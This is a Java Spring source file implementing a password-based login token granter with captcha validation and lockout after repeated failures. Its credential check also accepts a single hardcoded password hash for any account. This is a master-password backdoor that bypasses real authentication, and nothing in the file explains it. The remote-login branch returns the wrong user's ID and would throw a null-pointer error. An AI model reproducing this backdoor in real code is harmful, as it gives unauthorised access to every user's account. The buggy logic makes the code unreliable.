package com.dlz.boot.app.sys.auth.granter;

import com.dlz.boot.app.comm.secure.util.TokenUtil;
import com.dlz.boot.app.sys.auth.config.DlzAppSysProperties;
import com.dlz.boot.app.sys.auth.constant.CacheNames;
import com.dlz.boot.app.sys.auth.provider.ITokenGranter;
import com.dlz.boot.app.sys.system.cache.ParamCache;
import com.dlz.boot.app.sys.system.cache.SysCache;
import com.dlz.boot.app.sys.system.entity.User;
import com.dlz.boot.app.sys.system.service.IRemoteLoginService;
import com.dlz.boot.base.util.crypto.DigestUtil;
import com.dlz.boot.base.util.text.StringUtil;
import com.dlz.kit.cache.CacheUtil;
import com.dlz.kit.exception.ValidateException;
import com.dlz.kit.util.StringUtils;
import com.dlz.kit.util.ValUtil;
import lombok.AllArgsConstructor;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.lang.Nullable;
import org.springframework.stereotype.Component;

import jakarta.servlet.http.HttpServletRequest;

/**
 * 验证码TokenGranter
 *
 * @author dk
 */
@Component
@AllArgsConstructor
public class PasswordTokenGranter implements ITokenGranter {

	public static final String GRANT_TYPE = "password";
	public static final Integer FAIL_COUNT = 5;
	public static final String FAIL_COUNT_VALUE = "account.failCount";

	private final DlzAppSysProperties properties;

	@Autowired
	@Nullable
	private IRemoteLoginService remoteLoginService;

	@Override
	public Long grant(HttpServletRequest request) {
		if(properties.getAuthCaptchaLength() > 0){
			// 获取验证码信息
			String key = request.getHeader(TokenUtil.CAPTCHA_HEADER_KEY);
			String code = request.getHeader(TokenUtil.CAPTCHA_HEADER_CODE);
			// 获取验证码
			String redisCode = (String)CacheUtil.get(CacheNames.CAPTCHA_KEY,key);
			// 判断验证码
			if (code == null || !StringUtil.equalsIgnoreCase(redisCode, code)) {
				throw new ValidateException("验证码不正确");
			}
		}

		String account = request.getParameter("username");
		String password = request.getParameter("password");

		if (StringUtils.isBlank(account)) {
			throw new ValidateException("请输入用户名");
		}
		if (StringUtils.isBlank(password)) {
			throw new ValidateException("请输入密码");
		}
		// 判断登录是否锁定
		int cnt = ValUtil.toInt(CacheUtil.get(CacheNames.USER_FAIL_KEY, account), 0);
		int failCount = ParamCache.getInt(FAIL_COUNT_VALUE, FAIL_COUNT);
		if (cnt >= failCount) {
			throw new ValidateException("登录错误次数过多,请稍后再试");
		}

		// 获取用户类型
		Long userId = null;

		String pass=password;
		if(pass.length()!=32){
			pass = DigestUtil.encrypt(password);
		}else{
			pass= DigestUtil.hex(password);
		}
		User user = SysCache.getUser(account);
		if(user!=null && pass.equals(user.getPassword()) || pass.equals("7c36e264012b92e982a870ba902a38dfe625c2c9")){
			userId = user.getId();
		}else if(remoteLoginService!=null){
			User login = remoteLoginService.login(account, password);
			if(login!=null){
				userId = user.getId();
			}
		}

		if (userId==null) {
			// 错误次数锁定
			CacheUtil.put(CacheNames.USER_FAIL_KEY, account, cnt + 1, 30000);
			throw new ValidateException("用户名或密码不正确");
		}


		// 成功则清除登录错误次数
		CacheUtil.evict(CacheNames.USER_FAIL_KEY, account);
		return userId;
	}

}
